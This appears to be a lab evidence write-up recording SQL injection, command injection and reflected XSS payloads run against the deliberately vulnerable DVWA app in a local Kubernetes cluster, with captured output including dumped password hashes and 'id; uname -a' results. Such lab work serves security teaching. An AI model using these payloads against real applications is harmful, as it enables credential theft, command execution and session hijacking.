# Attack evidence

Captured by `./demo/attacks.sh` against DVWA running in the `kind-dvwa-lab`
cluster (namespace `dvwa`, NodePort 30080), DVWA security level `low`.
The raw HTTP responses are in `demo/evidence/`.

## 1. SQL Injection — `/vulnerabilities/sqli/`

Payload: `1' UNION SELECT user, password FROM users #`

```
First name: admin    Surname: admin
First name: admin    Surname: 5f4dcc3b5aa765d61d8327deb882cf99
First name: gordonb  Surname: e99a18c428cb38d5f260853678922e03
First name: 1337     Surname: 8d3533d75ae2c3966d7e0d4fcc69216b
First name: pablo    Surname: 0d107d09f5bbe40cade3de5c71e9e9b7
First name: smithy   Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

Result: every username and its MD5 password hash leaked through one input field.
(`5f4dcc3b...` is the MD5 of `password`.) Raw response: `evidence/1-sqli.html`.

## 2. Command Injection — `/vulnerabilities/exec/`

Payload: `127.0.0.1; id; uname -a`

```
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
...
4 packets transmitted, 4 received, 0% packet loss
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux dvwa-564dd5f759-dl8gd 6.10.14-linuxkit ... aarch64 GNU/Linux
```

Result: arbitrary commands run as `www-data` inside the DVWA pod (the hostname
is the pod name). Raw response: `evidence/2-command-injection.html`.

## 3. Reflected XSS — `/vulnerabilities/xss_r/`

Payload: `<script>alert(document.cookie)</script>`

```html
<pre>Hello <script>alert(document.cookie)</script></pre>
```

Result: the script tag comes back unescaped, so it runs in the victim's browser
and can read the session cookie. Raw response: `evidence/3-xss.html`.
